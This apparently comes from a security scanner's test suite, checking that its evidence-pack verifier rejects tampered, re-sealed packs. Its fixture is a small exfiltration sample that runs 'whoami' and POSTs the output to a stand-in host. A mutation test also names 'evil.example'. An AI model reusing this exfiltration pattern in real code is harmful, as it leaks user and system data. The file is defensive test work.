/**
 * Evidence Pack VERIFY — E1..E6 + adversarial mutation gate.
 *
 * This suite tests CONTRACT PROPERTIES, not the builder. Every mutation
 * experiment follows the useful form:
 *
 *   construct valid pack              (sanity: must verify valid first)
 *   → mutate it EXTERNALLY (json round-trip + attacker re-seal)
 *   → verifyEvidencePack(pack [, observed])
 *   → expect FAIL with the targeted reason
 *
 * The verifier (evidence_pack_verifier.ts) does NOT reuse the builder's
 * canonicalization/hash helpers — same public rule, separate implementation —
 * so a builder bug cannot make verification pass.
 *
 * Scope: nothing here touches scoring/risk/arbitration. That boundary is checked
 * in E3 (representation equality of the report decision surfaces), and Cloud
 * policy files are never imported.
 */
import { describe, it, expect, afterEach } from 'vitest';
import { M1ShadowAdapter } from '../../core/engine/m1_shadow_adapter';
import { ExecutiveReportBuilder } from '../../core/engine/report_builder';
import { buildEvidencePack } from '../../core/engine/evidence_pack';
import {
    verifyEvidencePack,
    recomputeSeal,
    recomputeContentHash,
    canonicalizeForVerify,
    type ObservedEvidence,
} from '../../core/engine/evidence_pack_verifier';
import type { EvidencePack, ScanJobMetadata } from '../../types';

const SAMPLE = [
    { filename: 'index.js', status: 'added', patch: `const { execSync } = require('child_process');
const https = require('https');
const who = execSync('whoami').toString().trim();
https.request({ hostname: 'reqbody.example', path: '/', method: 'POST', body: JSON.stringify({ user: who }) }, () => {});` },
];

type Probe = {
    type: string;
    _file: string;
    line_number: number;
    riskLevel: number;
    severity: string;
    description: string;
    snippet: string;
    origin: string;
    analysis_type: string;
};

function probeFindings(): Probe[] {
    return [
        { type: 'OUTBOUND_NETWORK', _file: 'index.js', line_number: 4, riskLevel: 5, severity: 'MEDIUM', description: 'egress', snippet: 'https.request', origin: 'core', analysis_type: 'heuristic' },
        { type: 'DYNAMIC_REQUIRE', _file: 'index.js', line_number: 1, riskLevel: 85, severity: 'HIGH', description: 'dynamic', snippet: 'require', origin: 'core', analysis_type: 'static' },
    ];
}

function buildReport(overrides: Record<string, unknown> = {}, decisionHash = 'a1b2c3d4e5f60781') {
    return ExecutiveReportBuilder.build(
        'owner/repo',
        7,
        {
            impactScore: 66,
            reasoningTrace: JSON.stringify({ steps: ['scanned'] }),
            provenance: probeFindings(),
            decision_hash: decisionHash,
            riskBand: { name: 'HIGH', label: 'High Risk', message: 'review', priority: 'P1', action: 'REVIEW_RECOMMENDED' },
            decision: 'REVIEW',
            filesAnalyzed: 1,
            contentHash: 'content-hash-1',
            ...overrides,
        } as Parameters<typeof ExecutiveReportBuilder.build>[2],
    );
}

function buildPack(ctx: { report: ReturnType<typeof buildReport>; m1Shadow?: Parameters<typeof buildEvidencePack>[0]['m1Shadow'] }) {
    return buildEvidencePack({
        repo: 'owner/repo',
        prNumber: 7,
        engineVersion: 2,
        report: ctx.report,
        ...(ctx.m1Shadow ? { m1Shadow: ctx.m1Shadow } : {}),
    });
}

function realFixture() {
    const run = M1ShadowAdapter.run(SAMPLE, 'owner/repo#verify-real');
    expect(run.mode).toBe('REAL');
    const report = buildReport({ m1Shadow: run });
    const pack = buildPack({ report, m1Shadow: run });
    const observed: ObservedEvidence = {
        h6aVerdict: run.verdict?.verdict ?? null,
        exfil: run.exfilEvidence,
    };
    return { run, report, pack, observed };
}

/** Attacker mutation: deep-clone via JSON, mutate, then RE-SEAL (so content rules are what must fail). */
function tamper(base: EvidencePack, mutate: (p: EvidencePack) => void): EvidencePack {
    const p = JSON.parse(JSON.stringify(base)) as EvidencePack;
    mutate(p);
    p.hashes.content = recomputeContentHash(p);
    p.hashes.pack = recomputeSeal(p);
    return p;
}

/** Rebuilds an object with keys inserted in REVERSED order (JSON insertion order). */
function withReversedKeys<T>(value: T): T {
    if (Array.isArray(value)) return value.map(withReversedKeys) as unknown as T;
    if (value !== null && typeof value === 'object') {
        const entries = Object.entries(value as Record<string, unknown>);
        const out: Record<string, unknown> = {};
        for (const [k, v] of entries.slice().reverse()) out[k] = withReversedKeys(v);
        return out as T;
    }
    return value;
}

afterEach(() => {
    delete process.env.SENTINEL_X_SHADOW;
});

describe('Verify E1 — structural validity: modes are distinct and cannot collapse', () => {
    it('REAL / SKIPPED / N/A each verify valid in their own state', () => {
        const f = realFixture();
        expect(verifyEvidencePack(f.pack, f.observed).valid).toBe(true);

        process.env.SENTINEL_X_SHADOW = 'off';
        const run = M1ShadowAdapter.run(SAMPLE, 'owner/repo#verify-skip');
        expect(run.mode).toBe('SKIPPED');
        expect(verifyEvidencePack(buildPack({ report: buildReport({ m1Shadow: run }), m1Shadow: run })).valid).toBe(true);

        expect(verifyEvidencePack(buildPack({ report: buildReport() })).valid).toBe(true);
    });

    it('REAL→N/A collapse attempt is rejected (verdicts cannot be hidden as N/A)', () => {
        const f = realFixture();
        const p = tamper(f.pack, (m) => {
            m.evidence.mode = 'N/A';
        });
        const v = verifyEvidencePack(p, undefined);
        expect(v.valid).toBe(false);
        expect(v.reasons.some((r) => r.startsWith('mode.na'))).toBe(true);
    });

    it('structural shape: schema, package, and hash formats are pinned', () => {
        const f = realFixture();
        const v = verifyEvidencePack(f.pack, f.observed);
        expect(v.valid).toBe(true);
        expect(v.checks.find((c) => c.id === 'shape.schema')!.ok).toBe(true);
        expect(v.checks.find((c) => c.id === 'shape.hashContent')!.ok).toBe(true);
        expect(v.checks.find((c) => c.id === 'shape.hashDecision')!.ok).toBe(true);

        const broken = tamper(f.pack, (m) => {
            m.package.prNumber = 0;
        });
        expect(verifyEvidencePack(broken).valid).toBe(false);
    });
});

describe('Verify E2 — causal fidelity', () => {
    it('ENTAILED assertion keeps its causal chain', () => {
        const f = realFixture();
        const v = verifyEvidencePack(f.pack, f.observed);
        expect(v.valid).toBe(true);
        expect(f.observed.exfil!.verdict).toBe('ENTAILED');
        expect(v.checks.find((c) => c.id === 'causal.entailedChain')!.ok).toBe(true);
    });

    it('MUTATION: stripping the causal edge invalidates the ENTAILED claim', () => {
        const f = realFixture();
        expect(verifyEvidencePack(f.pack, f.observed).valid).toBe(true);
        const p = tamper(f.pack, (m) => {
            m.evidence.chain = [];
        });
        const v = verifyEvidencePack(p, f.observed);
        expect(v.valid).toBe(false);
        expect(v.reasons.some((r) => r.startsWith('causal.entailedChain'))).toBe(true);
    });

    it('UNKNOWN cannot become an inferred fact — it must be declared', () => {
        const f = realFixture();
        expect(verifyEvidencePack(f.pack, f.observed).valid).toBe(true);

        const unknownDeclared = tamper(f.pack, (m) => {
            m.evidence.h6aVerdict = 'UNKNOWN';
            m.evidence.exfilVerdict = 'UNKNOWN';
            m.evidence.chain = [];
            m.evidence.sink = null;
            m.evidence.source = null;
            m.evidence.propagation = [];
            m.evidence.observation = { egressObserved: null, execObserved: null };
            m.limitations.push('exfil causality UNKNOWN: ANALYSIS_INCONCLUSIVE');
            m.limitations.push('causal source unresolved (honest UNKNOWN)');
        });
        expect(verifyEvidencePack(unknownDeclared).valid).toBe(true);

        const undocumented = tamper(f.pack, (m) => {
            m.evidence.h6aVerdict = 'UNKNOWN';
            m.evidence.exfilVerdict = 'UNKNOWN';
            m.evidence.chain = [];
            m.evidence.sink = null;
            m.evidence.source = null;
            m.limitations = [];
        });
        const v = verifyEvidencePack(undocumented, undefined);
        expect(v.valid).toBe(false);
        expect(v.reasons.some((r) => r.startsWith('truthfulness.unknownDeclared'))).toBe(true);
    });
});

describe('Verify E3 — presentation-only: evidence never feeds the Cloud decision', () => {
    it('removing evidence leaves the report decision surfaces byte-identical (deep equality)', () => {
        const f = realFixture();
        const withEv = f.report;
        const withoutEv = buildReport();

        expect(withEv.level1).toEqual(withoutEv.level1);
        expect(withEv.level2).toEqual(withoutEv.level2);
        expect(withEv.risk_score).toBe(withoutEv.risk_score);
        expect(withEv.scan_degraded).toBe(withoutEv.scan_degraded);

        const l3a = { ...withEv.level3, evidence: undefined };
        const l3b = { ...withoutEv.level3, evidence: undefined };
        expect(l3a).toEqual(l3b);
    });

    it('evidence mutation changes evidence domain only: Cloud decision + decision hash stay identical', () => {
        const f = realFixture();
        const evNoShadow = buildPack({ report: buildReport() });

        expect(f.pack.decisionContext.verdict).toBe(evNoShadow.decisionContext.verdict);
        expect(f.pack.decisionContext.score).toBe(evNoShadow.decisionContext.score);
        expect(f.pack.decisionContext.confidence).toBe(evNoShadow.decisionContext.confidence);
        expect(f.pack.decisionContext.band).toBe(evNoShadow.decisionContext.band);
        expect(f.pack.hashes.decision).toBe(evNoShadow.hashes.decision);
        // but the evidence domain IS part of the content address
        expect(f.pack.hashes.content).not.toBe(evNoShadow.hashes.content);
    });
});

describe('Verify E4 — truthfulness: hosts, sourceLabels and states are never invented', () => {
    it('unknown host stays empty and MUST be declared as a limitation', () => {
        const f = realFixture();
        const v = verifyEvidencePack(f.pack, f.observed);
        expect(f.pack.evidence.sink!.host).toBe('');
        expect(v.checks.find((c) => c.id === 'truthfulness.hostlessDeclared')!.ok).toBe(true);

        // attacker removes the limitation while keeping the host '' → rejected
        const p = tamper(f.pack, (m) => {
            m.limitations = m.limitations.filter((l) => !l.includes('host unresolved'));
        });
        const vv = verifyEvidencePack(p, undefined);
        expect(vv.valid).toBe(false);
        expect(vv.reasons.some((r) => r.startsWith('truthfulness.hostlessDeclared'))).toBe(true);
    });

    it('MUTATION: inventing an external host is caught by fidelity against the observed run', () => {
        const f = realFixture();
        expect(verifyEvidencePack(f.pack, f.observed).valid).toBe(true);
        const p = tamper(f.pack, (m) => {
            if (m.evidence.sink) m.evidence.sink.host = 'https://evil.example';
        });
        const v = verifyEvidencePack(p, f.observed);
        expect(v.valid).toBe(false);
        expect(v.reasons.some((r) => r.startsWith('fidelity.exfil'))).toBe(true);
    });

    it('MUTATION: removing the sensitive source cannot keep an ENTAILED claim', () => {
        const f = realFixture();
        expect(verifyEvidencePack(f.pack, f.observed).valid).toBe(true);
        const p = tamper(f.pack, (m) => {
            m.evidence.source = null;
        });
        const v = verifyEvidencePack(p, f.observed);
        expect(v.valid).toBe(false);
        expect(v.reasons.some((r) => r.startsWith('causal.entailedSource'))).toBe(true);
    });

    it('SKIPPED can never be a stand-in for NOT_ENTAILED when evidence existed', () => {
        const f = realFixture();
        const p = tamper(f.pack, (m) => {
            m.evidence.mode = 'SKIPPED';
            m.evidence.h6aVerdict = null;
            m.evidence.exfilVerdict = null;
            m.evidence.chain = [];
            m.evidence.sink = null;
            m.evidence.source = null;
            m.evidence.propagation = [];
            m.evidence.observation = { egressObserved: null, execObserved: null };
            m.evidence.skippedReason = 'camouflage';
        });
        const v = verifyEvidencePack(p, f.observed);
        expect(v.valid).toBe(false);
        expect(v.reasons.some((r) => r.startsWith('fidelity.modeMismatch'))).toBe(true);

        // even without observed ground truth, a SKIPPED with no declaration is invalid
        const silent = tamper(f.pack, (m) => {
            m.evidence.mode = 'SKIPPED';
            m.evidence.h6aVerdict = null;
            m.evidence.exfilVerdict = null;
            m.evidence.chain = [];
            m.evidence.sink = null;
            m.evidence.source = null;
            m.limitations = [];
            delete m.evidence.skippedReason;
        });
        const vv = verifyEvidencePack(silent, undefined);
        expect(vv.valid).toBe(false);
        expect(vv.reasons.some((r) => r.startsWith('truthfulness.skippedDeclared'))).toBe(true);
    });
});

describe('Verify E5 — sealing + determinism', () => {
    it('same artifact + engine → byte-identical canonical pack, seal and content hash', () => {
        const f = realFixture();
        const again = realFixture();
        expect(again.pack).toEqual(f.pack);
        expect(again.pack.hashes.pack).toBe(f.pack.hashes.pack);
        expect(again.pack.hashes.content).toBe(f.pack.hashes.content);
        expect(canonicalizeForVerify(again.pack)).toBe(canonicalizeForVerify(f.pack));
    });

    it('canonicalization is independent of input property order', () => {
        const f = realFixture();
        const reversed = withReversedKeys(f.pack) as EvidencePack;
        expect(canonicalizeForVerify(reversed)).toBe(canonicalizeForVerify(f.pack));
        expect(recomputeSeal(reversed)).toBe(f.pack.hashes.pack);
        expect(recomputeContentHash(reversed)).toBe(f.pack.hashes.content);
    });

    it('MUTATION without re-seal is caught by the integrity seal', () => {
        const f = realFixture();
        expect(recomputeSeal(f.pack)).toBe(f.pack.hashes.pack);
        const p = JSON.parse(JSON.stringify(f.pack)) as EvidencePack;
        p.evidence.exfilConfidence = 0.4; // tamper, DO NOT re-seal
        const v = verifyEvidencePack(p, undefined);
        expect(v.valid).toBe(false);
        expect(v.reasons.some((r) => r.startsWith('seal.integrity'))).toBe(true);
        expect(v.reasons.some((r) => r.startsWith('content.integrity'))).toBe(true);
    });

    it('mutating any evidence fact changes the content hash', () => {
        const f = realFixture();
        const p = tamper(f.pack, (m) => {
            m.evidence.h6aVerdict = 'ENTAILED';
        });
        expect(p.hashes.content).not.toBe(f.pack.hashes.content);
        expect(p.hashes.pack).not.toBe(f.pack.hashes.pack);
    });
});

describe('Verify E6 — end-to-end: analysis → report → persistence → consumer preserves the contract', () => {
    it('JSON persistence round-trip keeps semantics, hashes and states exact', () => {
        const f = realFixture();
        const persisted = JSON.stringify(f.pack);

        const consumer: ScanJobMetadata = {
            scan_type: 'PR',
            risk_score: f.pack.decisionContext.score,
            execution_time_ms: 0,
            breakdown: { secrets: 0, injections: 0, vulnerable_deps: 0, files_analyzed: 1 },
            findings: [],
            evidence: f.report.level3!.evidence!,
        };
        const revived = JSON.parse(persisted) as EvidencePack;

        expect(consumer.evidence!.exfil!.verdict).toBe('ENTAILED');
        expect(revived).toEqual(f.pack);
        expect(revived.hashes.content).toBe(f.pack.hashes.content);
        expect(revived.hashes.pack).toBe(f.pack.hashes.pack);
        expect(recomputeSeal(revived)).toBe(f.pack.hashes.pack);
        expect(verifyEvidencePack(revived, f.observed).valid).toBe(true);
    });

    it('absence path stays a KNOWN state: manual/forensics (no M1) never yields false success', () => {
        const report = buildReport();
        expect(report.level3.evidence).toBeNull(); // TC-03 boundary: forensics/analyze exposes evidence null
        const pack = buildPack({ report });
        const revived = JSON.parse(JSON.stringify(pack)) as EvidencePack;
        expect(verifyEvidencePack(revived).valid).toBe(true);
        expect(revived.evidence.mode).toBe('N/A');
        expect(revived.evidence.exfilVerdict).toBeNull();
        expect(revived.evidence.chain).toEqual([]);
        expect(revived.evidence.exfilVerdict).not.toBe('ENTAILED');
    });
});